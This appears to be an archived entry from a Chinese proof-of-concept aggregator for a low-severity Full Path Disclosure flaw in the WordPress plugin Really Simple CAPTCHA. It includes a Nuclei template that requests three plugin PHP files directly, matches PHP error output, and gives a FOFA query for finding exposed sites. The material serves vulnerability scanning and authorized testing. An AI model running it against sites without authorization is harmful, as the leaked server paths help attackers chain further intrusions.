---
title: 'wp-really-simple-captcha-fpd: WordPress Plugin Really Simple CAPTCHA - Full Path Disclosure'
cve: ''
severity: 低危
type: ''
vendor: wordpress
product: WordPress Plugin Really Simple CAPTCHA
published: '2026-01-16'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/wordpress/wp-really-simple-captcha-fpd.yaml
biupoc_url: https://poc.biu.life/ti/yeC5Vd6fsqIZBpNKf23hOtDCXTV19tqT12kowyvVd60nwGE55aXgLnihH2IQ4jQB94uCj0D4CCWMEdwBxWfyzbg-6Ff0GnOghRDf1w2ewSt8t868PTvH7ItkGek_qAZP39DEMrfgc-8cKw
references:
- https://pentest-tools.com/vulnerabilities-exploits/wordpress-plugin-really-simple-captcha-full-path-disclosure_28583
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v10.3.8
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/wordpress/wp-really-simple-captcha-fpd.yaml
---

# wp-really-simple-captcha-fpd: WordPress Plugin Really Simple CAPTCHA - Full Path Disclosure

> 数据来源：[BiuPoC](https://poc.biu.life/ti/yeC5Vd6fsqIZBpNKf23hOtDCXTV19tqT12kowyvVd60nwGE55aXgLnihH2IQ4jQB94uCj0D4CCWMEdwBxWfyzbg-6Ff0GnOghRDf1w2ewSt8t868PTvH7ItkGek_qAZP39DEMrfgc-8cKw) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：低危
- **影响产品**：WordPress Plugin Really Simple CAPTCHA
- **收录日期**：2026-01-16
- **PoC 状态**：Public

## 描述

WordPress Plugin Really Simple CAPTCHA was detected to be vulnerable to Full Path Disclosure, allowing unauthenticated attackers to obtain the full application path that could aid other attacks when combined with another vulnerability.

## PoC

```yaml
id: wp-really-simple-captcha-fpd

info:
  name: WordPress Plugin Really Simple CAPTCHA - Full Path Disclosure
  author: pussycat0x
  severity: low
  description: |
     WordPress Plugin Really Simple CAPTCHA was detected to be vulnerable to Full Path Disclosure, allowing unauthenticated attackers to obtain the full application path that could aid other attacks when combined with another vulnerability.
  reference:
    - https://wordpress.org/plugins/really-simple-captcha/
  metadata:
    max-request: 3
    verified: false
    fofa-query: body="wp-content/plugins/really-simple-captcha/"
  tags: wordpress,wp,wp-plugin,fpd,wp-really-simple-captcha,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/wp-content/plugins/really-simple-captcha/really-simple-captcha.php"
      - "{{BaseURL}}/wp-content/plugins/really-simple-captcha/includes/filesystem.php"
      - "{{BaseURL}}/wp-content/plugins/really-simple-captcha/uninstall.php"

    stop-at-first-match: true
    matchers:
      - type: dsl
        dsl:
          - 'contains_all(body, "Fatal error", "Uncaught Error:") || contains_all(body, "Warning:", "failed to open stream")'
          - 'status_code == 200 || status_code == 500'
          - 'contains(body, "really-simple-captcha")'
        condition: and
# digest: 4a0a00473045022100de1c1c7795c4ec71295df6c35c2acea75cc64ba7bd946ebf25a630cda2c6ab7b022017bd388b5e9f480574bd2f0db9ed14d28de74575522c8a9b9f02b1aa0c895db9:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2026/2026_wp-really-simple-captcha-fpd-wordpress-plugin-really-simple-captcha-full-path-disclosure.yaml`](../../pocs/2026/2026_wp-really-simple-captcha-fpd-wordpress-plugin-really-simple-captcha-full-path-disclosure.yaml)


## 参考链接

- https://pentest-tools.com/vulnerabilities-exploits/wordpress-plugin-really-simple-captcha-full-path-disclosure_28583
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v10.3.8
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/wordpress/wp-really-simple-captcha-fpd.yaml
